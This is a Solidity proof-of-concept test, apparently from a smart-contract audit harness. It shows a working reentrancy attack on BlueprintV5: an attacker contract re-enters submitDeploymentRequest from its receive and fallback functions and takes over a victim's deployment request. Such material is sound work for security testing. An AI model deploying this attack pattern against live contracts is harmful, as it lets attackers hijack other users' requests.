// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {BlueprintV5} from "../../src/BlueprintV5.sol";
import {BlueprintCore} from "../../src/BlueprintCore.sol";

contract ReentrantWorker_9001_L00_r2 {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryCount;

    constructor(BlueprintV5 _blueprint) {
        blueprint = _blueprint;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    receive() external payable {
        if (reentryCount < 1) {
            reentryCount++;
            blueprint.submitDeploymentRequest(projectId, requestID);
        }
    }

    fallback() external payable {
        if (reentryCount < 1) {
            reentryCount++;
            blueprint.submitDeploymentRequest(projectId, requestID);
        }
    }
}

contract Exploit_9001_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // 1. Victim creates an open deployment request (Status.Issued)
        address victim = address(0xBEEF);
        _victim(victim);
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server.example"
        );

        // 2. Attacker contract attempts to re-enter during acceptance
        ReentrantWorker_9001_L00_r2 attacker = new ReentrantWorker_9001_L00_r2(blueprint);
        _attacker(address(attacker));
        attacker.attack(projectId, requestID);

        // 3. Attacker is recorded as the worker; reentrancy must have fired
        (BlueprintCore.Status status, address deployWorkerAddr) =
            blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup));
        assertEq(deployWorkerAddr, address(attacker));
        assertEq(attacker.reentryCount(), 1, "no reentrancy occurred");
    }
}

